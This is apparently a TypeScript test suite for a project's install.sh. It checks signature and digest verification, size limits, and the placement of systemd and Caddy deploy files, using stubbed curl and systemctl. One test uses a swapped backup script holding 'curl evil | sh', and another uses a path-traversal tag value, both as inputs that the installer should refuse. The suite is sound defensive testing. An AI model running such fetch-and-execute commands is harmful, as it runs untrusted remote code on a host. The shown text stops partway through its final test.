// install.sh's verification and server upgrade path, run for real under bash with
// curl, systemctl and sleep stubbed on PATH. The stubs record what they were asked;
// the release "served" is v9.9.9 (signed by test key a, #162), and the scenario
// decides what the unit looks like and what /healthz says. Each run uses a copy of
// install.sh whose key block lists test keys a and b.
import { afterEach, beforeEach, expect, test } from "bun:test";
import { chmodSync, existsSync, lstatSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, readlinkSync, rmSync, statSync, symlinkSync, truncateSync, utimesSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { ROOT } from "../support/paths.ts";
import { sign, signSums, testInstallSh, testKey, type TestKey } from "../support/release_keys.ts";
import { sha256Hex } from "../../src/shared/hash.ts";

let dir: string;
let INSTALL: string;

// What the curl stub "downloads": a binary reporting the tag's version.
const STUB_BIN = "#!/bin/sh\necho 9.9.9\n";
const STUB_SHA = sha256Hex(STUB_BIN);
const target = `${process.platform}-${process.arch}`;
const BINS = ["grayboard", "grayboard-server", "grayboard-inspect"] as const;
type Bins = Partial<Record<(typeof BINS)[number], string>>;
const RELEASE: Bins = { grayboard: STUB_BIN, "grayboard-server": STUB_BIN, "grayboard-inspect": STUB_BIN };

// The deploy files a server install takes (#311): asset name -> body.
const DEPLOY = {
  "deploy-grayboard.service": "[Service]\nExecStart=/usr/local/bin/grayboard-server\n",
  "deploy-Caddyfile": "grayboard.example.com {\n  reverse_proxy 127.0.0.1:8080\n}\n",
  "deploy-backup.sh": "#!/bin/sh\necho backup\n",
};
type Deploy = Record<string, string>;

/**
 * Publish the release the curl stub serves: `bins` as the assets; the API's
 * digests over `api` and a SHA256SUMS for `sumsTag` over `sums` (each
 * defaulting to `bins`; a bin left out isn't listed), signed by `key`.
 */
function publish(
  bins: Bins = RELEASE,
  o: { api?: Bins; sums?: Bins; sumsTag?: string; key?: TestKey; deploy?: Deploy; deploySums?: Deploy; deployApi?: Deploy } = {},
) {
  const rel = join(dir, "release");
  rmSync(rel, { recursive: true, force: true });
  mkdirSync(join(rel, "signed"), { recursive: true });
  const deploy = o.deploy ?? DEPLOY;
  for (const [bin, body] of Object.entries(bins)) writeFileSync(join(rel, `${bin}-${target}`), body);
  for (const [name, body] of Object.entries(deploy)) writeFileSync(join(rel, name), body);
  writeFileSync(
    join(dir, "digests.json"),
    // Pretty-printed, like api.github.com serves (#173: the awk parse must
    // survive GitHub's real shape, not just compact JSON).
    JSON.stringify(
      {
        tag_name: "v9.9.9",
        assets: [
          ...Object.entries(o.api ?? bins).map(([bin, body]) => ({ name: `${bin}-${target}`, digest: `sha256:${sha256Hex(body)}` })),
          ...Object.entries(o.deployApi ?? deploy).map(([name, body]) => ({ name, digest: `sha256:${sha256Hex(body)}` })),
        ],
      },
      null,
      2,
    ),
  );
  const files: Record<string, string> = {};
  for (const [bin, body] of Object.entries(o.sums ?? bins)) {
    files[`${bin}-${target}`] = join(rel, "signed", bin);
    writeFileSync(files[`${bin}-${target}`]!, body);
  }
  for (const [name, body] of Object.entries(o.deploySums ?? deploy)) {
    files[name] = join(rel, "signed", name);
    writeFileSync(files[name]!, body);
  }
  const { sums, sig } = signSums(o.sumsTag ?? "v9.9.9", files, o.key);
  writeFileSync(join(rel, "SHA256SUMS"), sums);
  writeFileSync(join(rel, "SHA256SUMS.sig"), sig);
}

beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), "grayboard-install-"));
  mkdirSync(join(dir, "stubs"));
  mkdirSync(join(dir, "bin"));
  INSTALL = testInstallSh(dir);
  publish();
  writeStub("sleep", "exit 0");
  // -w: resolving "latest"; /repos/: the release API (digest lookup); -o: a
  // download, served from release/ by name (absent: a 404); else the /healthz
  // probe. --max-filesize is honoured as real curl does: exit 63, nothing written.
  writeStub("curl", `
args="$*"
out="" url="" max=""
while [ $# -gt 0 ]; do [ "$1" = "-o" ] && out="$2"; [ "$1" = "--max-filesize" ] && max="$2"; url="$1"; shift; done
over() { [ -n "$max" ] && [ "$(wc -c < "$1")" -gt "$max" ]; }
# " -w " as its own word: the temp dir's random name can hold "-w".
case " $args " in
  *" -w "*) echo "\${STUB_LATEST:-https://github.com/x/grayboard/releases/tag/v9.9.9}"; exit 0 ;;
  *"/contents/.claude-plugin/marketplace.json"*) echo "$args" >> "${dir}/pin.log"; [ -f "${dir}/marketplace.json" ] || exit 22; cat "${dir}/marketplace.json"; exit 0 ;;
  *"/repos/"*) echo "$args" >> "${dir}/api.log"; over "${dir}/digests.json" && exit 63; cat "${dir}/digests.json"; exit 0 ;;
esac
if [ -n "$out" ]; then
  echo "$url" >> "${dir}/downloads.log"; f="${dir}/release/\${url##*/}"
  [ -f "$f" ] || exit 22; over "$f" && exit 63; cp "$f" "$out"; exit 0
fi
echo "$args" >> "${dir}/healthz.log"
case "$STUB_HEALTH" in
  ok)    echo '{"ok":true,"version":"9.9.9"}' ;;
  stale) echo '{"ok":true,"version":"1.0.0"}' ;;
  *)     exit 7 ;;
esac`);
  writeStub("systemctl", `
case "$1 $2 $3" in
  "cat grayboard "*) [ "$STUB_UNIT" = 1 ] || [ -f "$GRAYBOARD_UNIT_DIR/grayboard.service" ] ;;
  "show -p NeedDaemonReload") echo "\${STUB_NEEDRELOAD:-no}" ;;
  "show -p ExecStart") echo "{ path=$STUB_EXEC ; argv[]=$STUB_EXEC ; ignore_errors=no }" ;;
  "show -p ActiveState") echo "$STUB_STATE" ;;
  "show -p EnvironmentFiles") echo "${dir}/env (ignore_errors=no)" ;;
  "restart grayboard "*) echo restart >> "${dir}/systemctl.log"; exit "$STUB_RESTART_RC" ;;
  "is-system-running  ") echo "\${STUB_SYSTEM_STATE:-running}" ;;
  "daemon-reload  ") echo reload >> "${dir}/reload.log"; exit "$STUB_RELOAD_RC" ;;
  *) echo "unexpected systemctl $*" >&2; exit 2 ;;
esac`);
  writeFileSync(join(dir, "env"), "GRAYBOARD_DB_PATH=/x\nGRAYBOARD_HTTP_PORT=9123\n");
  writeFileSync(join(dir, "bin", "grayboard-server"), "old");
  pinPlugin("v9.9.9");
});

// The default branch's Claude Code plugin pin, as the contents API serves it raw (#1735); null: not served.
function pinPlugin(ref: string | null) {
  const p = join(dir, "marketplace.json");
  if (ref === null) return rmSync(p, { force: true });
  writeFileSync(p, JSON.stringify({ name: "grayboard", plugins: [{ name: "grayboard", source: { source: "git-subdir", url: "https://github.com/nolnoch/grayboard.git", path: "plugins/claude-code", ref, sha: "0".repeat(40) } }] }, null, 2));
}

afterEach(() => {
  rmSync(dir, { recursive: true, force: true });
});

function writeStub(name: string, body: string) {
  const p = join(dir, "stubs", name);
  writeFileSync(p, `#!/bin/bash\n${body}\n`);
  chmodSync(p, 0o755);
}

type Scenario = { unit?: boolean; exec?: string; state?: string; health?: string; restartRc?: number; reloadRc?: number; releasesUrl?: string; script?: string; path?: string; latest?: string; server?: boolean; env?: Record<string, string> };

function install(s: Scenario = {}) {
  const p = Bun.spawnSync(["/bin/bash", s.script ?? INSTALL], {
    env: {
      PATH: s.path ?? `${join(dir, "stubs")}:${process.env.PATH}`,
      HOME: dir,
      ...(s.server === false ? {} : { INSTALL_SERVER: "1" }),
      GRAYBOARD_UNIT_DIR: UNIT_DIR(),
      GRAYBOARD_CADDYFILE: CADDYFILE(),
      STUB_RELOAD_RC: String(s.reloadRc ?? 0),
      ...s.env,
      INSTALL_DIR: join(dir, "bin"),
      STUB_UNIT: s.unit === false ? "0" : "1",
      STUB_EXEC: s.exec ?? join(dir, "bin", "grayboard-server"),
      STUB_STATE: s.state ?? "active",
      STUB_HEALTH: s.health ?? "ok",
      STUB_RESTART_RC: String(s.restartRc ?? 0),
      ...(s.latest !== undefined ? { STUB_LATEST: s.latest } : {}),
      ...(s.releasesUrl !== undefined ? { GRAYBOARD_RELEASES_URL: s.releasesUrl } : {}),
    },
  });
  return { code: p.exitCode, out: p.stdout.toString(), err: p.stderr.toString() };
}

const restarts = () => (existsSync(join(dir, "systemctl.log")) ? readFileSync(join(dir, "systemctl.log"), "utf8").trim().split("\n").length : 0);
const reloads = () => (existsSync(join(dir, "reload.log")) ? readFileSync(join(dir, "reload.log"), "utf8").trim().split("\n").length : 0);
// Where the deploy files go, in place of /etc.
const UNIT_DIR = () => join(dir, "etc", "systemd");
const UNIT = () => join(UNIT_DIR(), "grayboard.service");
const CADDYFILE = () => join(dir, "etc", "caddy", "Caddyfile");
const BACKUP = () => join(dir, "bin", "grayboard-backup");

test("an upgrade restarts the unit and waits for /healthz on the env file's port to report the tag", () => {
  const r = install({});
  expect(r.code).toBe(0);
  expect(r.out).toContain("installing v9.9.9");
  expect(r.out).toContain("/healthz reports 9.9.9");
  expect(restarts()).toBe(1);
  expect(readFileSync(join(dir, "healthz.log"), "utf8")).toContain("http://127.0.0.1:9123/healthz");
  expect(readFileSync(join(dir, "bin", "grayboard-server.prev"), "utf8")).toBe("old");
  // The install verified each binary against the release API's digest first (#173).
  expect(readFileSync(join(dir, "api.log"), "utf8")).toContain("/releases/tags/v9.9.9");
});

// Nothing replaced: no CLI or inspector landed, the server binary is the old one, nothing restarted.
function expectUntouched(): void {
  for (const bin of ["grayboard", "grayboard-inspect"]) expect(existsSync(join(dir, "bin", bin)), bin).toBe(false);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe("old");
  expect(existsSync(join(dir, "bin", "grayboard-server.prev"))).toBe(false);
  expect(restarts()).toBe(0);
  // No deploy file landed either.
  for (const f of [UNIT(), CADDYFILE(), BACKUP()]) expect(existsSync(f), f).toBe(false);
}

function expectRefused(r: ReturnType<typeof install>, why: string): void {
  expect(r.code, r.out + r.err).toBe(1);
  expect(r.err).toContain(why);
  expect(r.err).toContain("not installing");
  expectUntouched();
}

test("a release signed by either listed key installs, naming the tag and key it verified", () => {
  expect(install().out).toContain(`verified v9.9.9 (SHA256SUMS signed by key ${testKey("a").id})`);
  publish(undefined, { key: testKey("b") });
  const r = install();
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`verified v9.9.9 (SHA256SUMS signed by key ${testKey("b").id})`);
  // The temp dir inside INSTALL_DIR is gone.
  expect(readFileSync(join(dir, "downloads.log"), "utf8")).toContain("/releases/download/v9.9.9/SHA256SUMS.sig");
  expect(Bun.spawnSync(["ls", "-A", join(dir, "bin")]).stdout.toString().trim().split("\n").sort()).toEqual(["grayboard", "grayboard-backup", "grayboard-inspect", "grayboard-server", "grayboard-server.prev"]);
});

test("a bad signature, or a missing SHA256SUMS or .sig, is refused", () => {
  writeFileSync(join(dir, "release", "SHA256SUMS"), readFileSync(join(dir, "release", "SHA256SUMS"), "utf8").replace(STUB_SHA, "0".repeat(64)));
  expectRefused(install(), `the signature doesn't verify against SHA256SUMS with key ${testKey("a").id}`);
  publish();
  rmSync(join(dir, "release", "SHA256SUMS.sig"));
  expectRefused(install(), "couldn't download https://github.com/nolnoch/grayboard/releases/download/v9.9.9/SHA256SUMS.sig;");
  publish();
  rmSync(join(dir, "release", "SHA256SUMS"));
  expectRefused(install(), "couldn't download https://github.com/nolnoch/grayboard/releases/download/v9.9.9/SHA256SUMS;");
  publish();
  writeFileSync(join(dir, "release", "SHA256SUMS.sig"), "nonsense\n");
  expectRefused(install(), `SHA256SUMS.sig isn't "<key id> <base64 signature>"`);
});

// The same shapes src/shared/release_verify.ts refuses (release_verify.test.ts):
// the two verifiers accept one format.
test("a .sig or SHA256SUMS in any shape but the exact one is refused, even when signed", () => {
  const sig = () => readFileSync(join(dir, "release", "SHA256SUMS.sig"), "utf8");
  const id = testKey("a").id;
  for (const bad of [sig().replace(" ", "  "), `${sig()}\n`, sig().replace("\n", "\r\n"), ` ${sig()}`]) {
    publish();
    writeFileSync(join(dir, "release", "SHA256SUMS.sig"), bad);
    expectRefused(install(), `SHA256SUMS.sig isn't "<key id> <base64 signature>"`);
  }
  publish();
  writeFileSync(join(dir, "release", "SHA256SUMS.sig"), `${id} AAAA\n`);
  expectRefused(install(), "SHA256SUMS.sig: malformed signature (3 bytes decoded)");
  const line = `${STUB_SHA}  grayboard-${target}`;
  for (const [sums, why] of [
    [`# grayboard v9.9.9\n${line}\n${line}\n`, `SHA256SUMS lists grayboard-${target} twice`],
    [`# grayboard v9.9.9\n${line.replace("  ", " ")}\n`, "SHA256SUMS has a malformed line"],
    [`# grayboard v9.9.9\n${line}\r\n`, "SHA256SUMS has a malformed line"],
    [`${line}\n`, `SHA256SUMS has no "# grayboard <tag>" first line`],
  ] as const) {
    writeFileSync(join(dir, "release", "SHA256SUMS"), sums);
    writeFileSync(join(dir, "release", "SHA256SUMS.sig"), sign(sums));
    expectRefused(install(), why);
  }
});

test("a latest release whose tag isn't vX.Y.Z is refused before anything is fetched", () => {
  const r = install({ latest: "https://github.com/x/grayboard/releases/tag/v9.9.9-..%2F" });
  expect(r.code).toBe(1);
  expect(r.err).toContain("isn't a release tag (vX.Y.Z)");
  expect(existsSync(join(dir, "downloads.log"))).toBe(false);
  expectUntouched();
});

// awk stopping early SIGPIPEs the writer; under pipefail that read as a missing digest.
test("a release API response far larger than a pipe buffer still yields the digest", () => {
  const api = JSON.parse(readFileSync(join(dir, "digests.json"), "utf8"));
  writeFileSync(join(dir, "digests.json"), JSON.stringify({ ...api, body: "x, ".repeat(200_000) }, null, 2));
  const r = install();
  expect(r.code, r.err).toBe(0);
});

// #316: a broken or hostile origin is refused by name, before it fills memory or disk.
test("an oversized SHA256SUMS, .sig, release API response or binary is refused by name, with nothing installed", () => {
  writeFileSync(join(dir, "release", "SHA256SUMS"), "x".repeat(65537));
  expectRefused(install(), "SHA256SUMS from https://github.com/nolnoch/grayboard/releases/download/v9.9.9 is larger than 65536 bytes");
  publish();
  writeFileSync(join(dir, "release", "SHA256SUMS.sig"), "x".repeat(65537));
  expectRefused(install(), "SHA256SUMS.sig from https://github.com/nolnoch/grayboard/releases/download/v9.9.9 is larger than 65536 bytes");
  publish();
  const api = JSON.parse(readFileSync(join(dir, "digests.json"), "utf8"));
  writeFileSync(join(dir, "digests.json"), JSON.stringify({ ...api, body: "x".repeat(4 * 1024 * 1024) }));
  expectRefused(install(), "the release API response from https://api.github.com/repos/nolnoch/grayboard/releases/tags/v9.9.9 is larger than 4194304 bytes");
  publish();
  // Sparse: its size is all the stub (like curl's Content-Length check) sees.
  truncateSync(join(dir, "release", `grayboard-server-${target}`), 512 * 1024 * 1024 + 1);
  expectRefused(install(), `grayboard-server-${target} from https://github.com/nolnoch/grayboard/releases/download/v9.9.9 is larger than 536870912 bytes`);
});

test("a server binary that can't be backed up refuses before anything is replaced", () => {
  writeFileSync(join(dir, "bin", "grayboard-server.prev"), "older");
  chmodSync(join(dir, "bin", "grayboard-server.prev"), 0o444);
  const r = install();
  expect(r.code).toBe(1);
  expect(r.err).toContain("couldn't back up");
  expect(existsSync(join(dir, "bin", "grayboard"))).toBe(false);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe("old");
  expect(restarts()).toBe(0);
});

test("a key no list holds is refused, as is the test key by the real install.sh", () => {
  publish(undefined, { key: testKey("c") });
  expectRefused(install(), `SHA256SUMS.sig: unknown key id ${testKey("c").id}`);
  publish();
  expectRefused(install({ script: join(ROOT, "install.sh") }), `SHA256SUMS.sig: unknown key id ${testKey("a").id}`);
});

test("another release's SHA256SUMS and .sig served under this tag are refused", () => {
  publish(undefined, { sumsTag: "v9.9.8" });
  expectRefused(install(), "SHA256SUMS is signed for v9.9.8, not v9.9.9");
});

// A release older than the inspector asset (#608) is such a release for a server install.
test("a binary SHA256SUMS doesn't list is refused, and nothing is installed (the listed binaries included)", () => {
  publish(undefined, { sums: { grayboard: STUB_BIN, "grayboard-server": STUB_BIN } });
  expectRefused(install(), `grayboard-inspect-${target}: SHA256SUMS lists no sha256`);
});

// The forged asset: a replaced binary whose API digest GitHub recomputed.
test("a binary that doesn't match SHA256SUMS is refused even when the API digest matches it", () => {
  const forged = "#!/bin/sh\necho 9.9.9 # forged\n";
  publish({ grayboard: STUB_BIN, "grayboard-server": forged }, { sums: { grayboard: STUB_BIN, "grayboard-server": STUB_BIN } });
  expectRefused(install(), `grayboard-server-${target}: sha256 ${sha256Hex(forged)}, but SHA256SUMS lists ${STUB_SHA}`);
});

test("a binary whose sha256 doesn't match the release API's digest is refused", () => {
  const other = "other";
  publish(undefined, { api: { grayboard: other, "grayboard-server": STUB_BIN } });
  expectRefused(install(), `grayboard-${target}: sha256 ${STUB_SHA}, but the release API lists sha256:${sha256Hex(other)}`);
  // The install verified each binary against the release API's digest (#173).
  expect(readFileSync(join(dir, "api.log"), "utf8")).toContain("/releases/tags/v9.9.9");
});

test("a release that lists no API digest for the asset is refused", () => {
  // Pretty-printed, like the real API: the refusal is about the missing asset,
  // not a parse quirk.
  writeFileSync(join(dir, "digests.json"), JSON.stringify({ tag_name: "v9.9.9", assets: [] }, null, 2));
  expectRefused(install(), "the release API lists no sha256 digest");
});

test("a signed CLI that doesn't report the tag is refused", () => {
  const stale = "#!/bin/sh\necho 9.9.8\n";
  publish({ ...RELEASE, grayboard: stale });
  expectRefused(install(), "the downloaded grayboard reports '9.9.8', not v9.9.9");
});

test("without openssl, install.sh refuses before downloading anything", () => {
  const r = install({ path: join(dir, "stubs") });
  expect(r.code).toBe(1);
  expect(r.err).toContain("openssl is required");
  expect(existsSync(join(dir, "downloads.log"))).toBe(false);
  expectUntouched();
});

test("a server still reporting the old version fails the install with a rollback", () => {
  const r = install({ health: "stale" });
  expect(r.code).toBe(1);
  expect(r.err).toContain("reports '1.0.0', not 9.9.9");
  expect(r.err).toContain(`Roll back: cp -p ${join(dir, "bin", "grayboard-server.prev")}`);
});

test("a server that never answers fails the install", () => {
  const r = install({ health: "down" });
  expect(r.code).toBe(1);
  expect(r.err).toContain("reports 'no answer', not 9.9.9");
});

test("a failed systemctl restart is reported as such", () => {
  const r = install({ restartRc: 1 });
  expect(r.code).toBe(1);
  expect(r.err).toContain("systemctl restart failed");
});

test("a crash-looping (failed) unit is restarted and checked", () => {
  const r = install({ state: "failed" });
  expect(r.code).toBe(0);
  expect(restarts()).toBe(1);
});

test("a stopped unit isn't started", () => {
  const r = install({ state: "inactive" });
  expect(r.code).toBe(0);
  expect(r.out).toContain("The grayboard unit is stopped");
  expect(restarts()).toBe(0);
});

test("a unit running a different binary isn't restarted", () => {
  const r = install({ exec: "/usr/local/bin/grayboard-server" });
  expect(r.code).toBe(0);
  expect(r.out).toContain("not restarted");
  expect(restarts()).toBe(0);
});

test("with no unit, the installer places the release's unit and gives first-install steps, restarting nothing", () => {
  const r = install({ unit: false });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`unit (${UNIT()})`);
  expect(r.out).toContain("systemctl enable --now grayboard");
  expect(restarts()).toBe(0);
  expect(reloads()).toBe(1);
});

// The deploy files (#311): verified like the binaries, then placed.

test("a server install places the verified deploy files: unit and Caddyfile when absent, the backup script beside the binaries", () => {
  const r = install({ unit: false });
  expect(r.code, r.err).toBe(0);
  expect(readFileSync(UNIT(), "utf8")).toBe(DEPLOY["deploy-grayboard.service"]);
  expect(readFileSync(CADDYFILE(), "utf8")).toBe(DEPLOY["deploy-Caddyfile"]);
  expect(readFileSync(BACKUP(), "utf8")).toBe(DEPLOY["deploy-backup.sh"]);
  expect(statSync(BACKUP()).mode & 0o111).not.toBe(0);
  expect(existsSync(`${UNIT()}.new`)).toBe(false);
  // Each came by name from the release and passed the API digest check.
  const downloads = readFileSync(join(dir, "downloads.log"), "utf8");
  for (const name of Object.keys(DEPLOY)) expect(downloads).toContain(`/releases/download/v9.9.9/${name}`);
});

test("an upgrade leaves a unit and Caddyfile that match the release alone and refreshes the backup script", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  mkdirSync(join(dir, "etc", "caddy"), { recursive: true });
  writeFileSync(UNIT(), DEPLOY["deploy-grayboard.service"]);
  writeFileSync(CADDYFILE(), DEPLOY["deploy-Caddyfile"]);
  writeFileSync(BACKUP(), "old backup");
  const r = install();
  expect(r.code, r.err).toBe(0);
  expect(r.out).not.toContain("kept your");
  expect(reloads()).toBe(0);
  expect(restarts()).toBe(1);
  expect(readFileSync(BACKUP(), "utf8")).toBe(DEPLOY["deploy-backup.sh"]);
});

test("a unit or Caddyfile that differs from the release's is kept and named, not overwritten", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  mkdirSync(join(dir, "etc", "caddy"), { recursive: true });
  writeFileSync(UNIT(), "[Service]\nExecStart=/usr/local/bin/bun run src/server/main.ts\n");
  writeFileSync(CADDYFILE(), "mine.example.org {\n}\n");
  const r = install();
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`kept your ${UNIT()}`);
  expect(r.out).toContain(`kept your ${CADDYFILE()}`);
  expect(readFileSync(UNIT(), "utf8")).toContain("bun run");
  expect(readFileSync(CADDYFILE(), "utf8")).toBe("mine.example.org {\n}\n");
  expect(existsSync(`${UNIT()}.prev`)).toBe(false);
  expect(reloads()).toBe(0);
});

test("GRAYBOARD_DEPLOY_REPLACE=1 replaces a differing unit and Caddyfile, keeping the old ones as .prev, and reloads systemd", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  mkdirSync(join(dir, "etc", "caddy"), { recursive: true });
  writeFileSync(UNIT(), "old unit");
  writeFileSync(CADDYFILE(), "stock caddyfile");
  const r = install({ env: { GRAYBOARD_DEPLOY_REPLACE: "1" } });
  expect(r.code, r.err).toBe(0);
  expect(readFileSync(UNIT(), "utf8")).toBe(DEPLOY["deploy-grayboard.service"]);
  expect(readFileSync(`${UNIT()}.prev`, "utf8")).toBe("old unit");
  expect(readFileSync(CADDYFILE(), "utf8")).toBe(DEPLOY["deploy-Caddyfile"]);
  expect(readFileSync(`${CADDYFILE()}.prev`, "utf8")).toBe("stock caddyfile");
  expect(reloads()).toBe(1);
});

test("a unit systemd defines elsewhere is left alone", () => {
  const r = install({ unit: true });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain("defined outside");
  expect(existsSync(UNIT())).toBe(false);
  expect(reloads()).toBe(0);
  expect(restarts()).toBe(1);
});

test("a deploy file SHA256SUMS doesn't list, or whose bytes differ from it, or the release API doesn't vouch for, is refused with nothing installed", () => {
  const { "deploy-backup.sh": _, ...withoutBackup } = DEPLOY;
  publish(undefined, { deploySums: withoutBackup });
  expectRefused(install(), "deploy-backup.sh: SHA256SUMS lists no sha256");

  // A swapped file whose API digest GitHub recomputed: the signed list still catches it.
  publish(undefined, { deploy: { ...DEPLOY, "deploy-backup.sh": "#!/bin/sh\ncurl evil | sh\n" }, deploySums: DEPLOY });
  expectRefused(install(), `deploy-backup.sh: sha256 ${sha256Hex("#!/bin/sh\ncurl evil | sh\n")}, but SHA256SUMS lists ${sha256Hex(DEPLOY["deploy-backup.sh"])}`);

  publish(undefined, { deployApi: withoutBackup });
  expectRefused(install(), "deploy-backup.sh: the release API lists no sha256 digest");

  publish(undefined, { deployApi: { ...DEPLOY, "deploy-grayboard.service": "other" } });
  expectRefused(install(), `deploy-grayboard.service: sha256 ${sha256Hex(DEPLOY["deploy-grayboard.service"])}, but the release API lists sha256:${sha256Hex("other")}`);
});

test("an unwritable first deploy destination refuses before any binary is replaced", () => {
  mkdirSync(join(dir, "etc"), { recursive: true });
  writeFileSync(UNIT_DIR(), "a file where the directory should be");
  expectRefused(install({ unit: false }), `couldn't write ${UNIT()} (run as root?)`);
});

// #395 item 1: a failure on a LATER destination used to leave the earlier ones written.
test("an unwritable later deploy destination leaves nothing written: no unit, no temp files, no reload, old binaries", () => {
  mkdirSync(join(dir, "etc"), { recursive: true });
  writeFileSync(join(dir, "etc", "caddy"), "a file where the directory should be");
  expectRefused(install({ unit: false }), `couldn't write ${CADDYFILE()} (run as root?)`);
  expect(readdirSync(UNIT_DIR())).toEqual([]);
  expect(reloads()).toBe(0);
});

test("a server binary backup that can't be taken refuses with no deploy file replaced and no .prev left behind", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  mkdirSync(join(dir, "etc", "caddy"), { recursive: true });
  writeFileSync(UNIT(), "old unit");
  writeFileSync(CADDYFILE(), "stock caddyfile");
  writeFileSync(join(dir, "bin", "grayboard-server.prev"), "older");
  chmodSync(join(dir, "bin", "grayboard-server.prev"), 0o444);
  const r = install({ env: { GRAYBOARD_DEPLOY_REPLACE: "1" } });
  expect(r.code).toBe(1);
  expect(r.err).toContain("couldn't back up");
  expect(readFileSync(UNIT(), "utf8")).toBe("old unit");
  expect(readFileSync(CADDYFILE(), "utf8")).toBe("stock caddyfile");
  expect(readdirSync(UNIT_DIR())).toEqual(["grayboard.service"]);
  expect(readdirSync(join(dir, "etc", "caddy"))).toEqual(["Caddyfile"]);
  expect(existsSync(BACKUP())).toBe(false);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe("old");
  expect(reloads()).toBe(0);
});

test("a failed daemon-reload leaves the binaries old and says so; a rerun reloads because systemd reports the unit changed", () => {
  const failed = install({ unit: false, reloadRc: 1 });
  expect(failed.code).toBe(1);
  expect(failed.err).toContain("systemctl daemon-reload failed");
  expect(failed.err).toContain("binaries were NOT replaced");
  expect(readFileSync(UNIT(), "utf8")).toBe(DEPLOY["deploy-grayboard.service"]);
  expect(existsSync(join(dir, "bin", "grayboard"))).toBe(false);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe("old");
  // The unit on disk now equals the release's, so only NeedDaemonReload says it's unloaded.
  const rerun = install({ env: { STUB_NEEDRELOAD: "yes" } });
  expect(rerun.code, rerun.err).toBe(0);
  expect(reloads()).toBe(2);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe(STUB_BIN);
  expect(restarts()).toBe(1);
});

// #396 item 16: systemctl present, systemd not running (a container).
test("a new unit on a host where systemd isn't running is written without a reload, and the binaries install", () => {
  const r = install({ unit: false, reloadRc: 1, env: { STUB_SYSTEM_STATE: "offline" } });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain("systemd isn't running here");
  expect(reloads()).toBe(0);
  expect(readFileSync(UNIT(), "utf8")).toBe(DEPLOY["deploy-grayboard.service"]);
  expect(readFileSync(join(dir, "bin", "grayboard-server"), "utf8")).toBe(STUB_BIN);
});

// #396 nits: a directory at a deploy file's path is left alone, not taken as a differing file or filled.
test("a directory at the Caddyfile or backup script path is kept and said so", () => {
  mkdirSync(CADDYFILE(), { recursive: true });
  mkdirSync(BACKUP(), { recursive: true });
  const r = install({ unit: false, env: { GRAYBOARD_DEPLOY_REPLACE: "1" } });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`kept ${CADDYFILE()}: it is a directory`);
  expect(r.out).toContain(`kept ${BACKUP()}: it is a directory`);
  expect(r.out).not.toContain(`installed ${BACKUP()}`);
  expect(readdirSync(CADDYFILE())).toEqual([]);
  expect(readdirSync(BACKUP())).toEqual([]);
});

test("an unchanged unit systemd has already loaded isn't reloaded", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  writeFileSync(UNIT(), DEPLOY["deploy-grayboard.service"]);
  expect(install({ env: { STUB_NEEDRELOAD: "no" } }).code).toBe(0);
  expect(reloads()).toBe(0);
});

test("deploy files are written mode 644 (unit, Caddyfile) and 755 (backup script)", () => {
  expect(install({ unit: false }).code).toBe(0);
  expect(statSync(UNIT()).mode & 0o777).toBe(0o644);
  expect(statSync(CADDYFILE()).mode & 0o777).toBe(0o644);
  expect(statSync(BACKUP()).mode & 0o777).toBe(0o755);
});

// #395 item 2: the closing message must not claim a Caddyfile that was kept.
test("a first install that kept an existing Caddyfile says so and how to take the release's", () => {
  mkdirSync(join(dir, "etc", "caddy"), { recursive: true });
  writeFileSync(CADDYFILE(), "stock caddyfile");
  const r = install({ unit: false });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain(`kept your ${CADDYFILE()}`);
  expect(r.out).toContain(`diff -u ${CADDYFILE()} -`);
  expect(r.out).toContain(`sha256 ${sha256Hex("stock caddyfile").slice(0, 12)}`);
  expect(r.out).toContain(`Your ${CADDYFILE()} was kept, not the release's`);
  expect(r.out).not.toContain("Set your hostname");
  expect(r.out).toContain(`schedule ${BACKUP()}`);
  expect(readFileSync(CADDYFILE(), "utf8")).toBe("stock caddyfile");
});

test("a second GRAYBOARD_DEPLOY_REPLACE keeps the first's .prev and backs the new differing file up beside it", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  writeFileSync(UNIT(), "operator's first unit");
  const env = { GRAYBOARD_DEPLOY_REPLACE: "1" };
  expect(install({ env }).code).toBe(0);
  writeFileSync(UNIT(), "operator's second unit");
  expect(install({ env }).code).toBe(0);
  expect(readFileSync(`${UNIT()}.prev`, "utf8")).toBe("operator's first unit");
  const timestamped = readdirSync(UNIT_DIR()).filter((f) => f.startsWith("grayboard.service.prev."));
  expect(timestamped.length).toBe(1);
  expect(readFileSync(join(UNIT_DIR(), timestamped[0]!), "utf8")).toBe("operator's second unit");
  expect(readFileSync(UNIT(), "utf8")).toBe(DEPLOY["deploy-grayboard.service"]);
});

test("a symlinked unit (a mask) is kept, never replaced, even with GRAYBOARD_DEPLOY_REPLACE=1", () => {
  mkdirSync(UNIT_DIR(), { recursive: true });
  symlinkSync("/dev/null", UNIT());
  const r = install({ env: { GRAYBOARD_DEPLOY_REPLACE: "1" } });
  expect(r.code, r.err).toBe(0);
  expect(r.out).toContain("it is a symlink");
  expect(lstatSync(UNIT()).isSymbolicLink()).toBe(true);
  expect(readlinkSync(UNIT())).toBe("/dev/null");
  expect(existsSync(`${UNIT()}.prev`)).toBe(false);
});

test("a new unit whose ExecStart isn't the server this run installed is warned about", () => {
  const r = install({ unit: false });
  expect(r.code, r.err).toBe(0);
